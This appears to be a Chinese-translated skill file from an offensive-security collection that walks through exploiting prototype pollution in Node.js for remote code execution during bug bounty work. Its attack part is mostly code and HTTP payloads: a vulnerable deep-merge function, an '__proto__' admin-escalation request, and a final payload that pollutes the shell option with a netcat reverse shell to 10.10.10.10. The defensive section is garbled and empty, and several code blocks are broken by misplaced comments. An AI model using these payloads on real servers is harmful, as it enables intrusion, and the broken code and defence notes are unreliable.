---
name: prototype-pollution-rce
title: 原型污染到 RCE（Node.js）
description: 识别并利用 JavaScript/Node.js 应用中的原型污染漏洞。本技能涵盖从污染 `Object.prototype` 到识别功能性 gadget（如 `child_process.spawn`）以实现远程代码执行（RCE）的完整过程。
platforms: [all]
severity_hint: 按实际影响评估（原难度：advanced）
tags: [prototype-pollution, javascript, nodejs, rce, bug-hunting, web-security]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/web-vulnerabilities/prototype-pollution-rce/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# 原型污染到 RCE（Node.js）

## 使用场景
- 当审计对用户可控的 JSON 数据执行深度合并、克隆或路径赋值的 JavaScript（客户端）或 Node.js（服务端）应用时。
- 用于将一个看似次要的逻辑缺陷（修改对象属性）升级为后端服务器上的完整远程代码执行。


## 前置条件
- 来自漏洞赏金项目的授权范围与目标 URL
- 已配置浏览器代理的 Burp Suite Professional（或 Community）
- 熟悉 OWASP Top 10 与常见 Web 漏洞类别
- 用于模糊测试与枚举的 SecLists 字典

## 工作流程

### 阶段 1：识别污染向量（Sink）

```javascript
# 概念：深度合并 const merge = (target, source) => {
    for (let attr in source) {
        if (typeof(target[attr]) === "object" && typeof(source[attr]) === "object") {
            merge(target[attr], source[attr]); // VULNERABLE } else {
            target[attr] = source[attr];
        }
    }
    return target;
};
```

### 阶段 2：测试污染

```http
# POST /api/settings HTTP/1.1
Content-Type: application/json

{"__proto__": {"isAdmin": true}}

# ```

### 阶段 3：寻找 gadget（通往 RCE 的路径）

```javascript
# const { execSync } = require('child_process');

function executeCommand(opts) {
    // let shell = opts.shell || '/bin/sh'; 
    execSync('echo hello', { shell: shell });
}
```

### 阶段 4：利用（污染 gadget）

```http
# POST /api/settings HTTP/1.1
Content-Type: application/json

{
  "__proto__": {
    "shell": "node -e 'require(\"child_process\").execSync(\"nc -e /bin/sh 10.10.10.10 4444\")'"
  }
}
```

#### 决策点 🔀
```mermaid
flowchart TD
    A[Test Prototype ] --> B{Pollution Verified ]}
    B -->|Yes| C[Find Gadgets ]
    B -->|No| D[Check Alternate ]
    C --> E[Exploit RCE ]
```


## 🔵 蓝队检测与防御
- **输入清洗**：**安全的合并库**：**Object.freeze() / Object.create(null)**：关键概念
| 概念 | 描述 |
|---------|-------------|
## 输出格式
```
Prototype Pollution Rce — 评估报告
============================================================
目标：[目标标识]
评估人员：[操作员姓名]
日期：[评估日期]
范围：[授权范围]
MITRE ATT&CK：[相关技术 ID]

发现摘要：
  [发现 1]：[严重程度] — [简要描述]
  [发现 2]：[严重程度] — [简要描述]

详细结果：
  阶段 1：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

  阶段 2：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

风险评级：[严重/高/中/低/信息]
建议：
  1. [立即修复步骤]
  2. [长期加固措施]
  3. [监控/检测改进]
```


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- PortSwigger：[原型污染](https://portswigger.net/web-security/prototype-pollution)
- Infosec Writeups：[NodeJS 原型污染到 RCE](https://infosecwriteups.com/javascript-prototype-pollution-practice-of-finding-and-exploitation-f97284333b2)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/web-vulnerabilities/prototype-pollution-rce/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
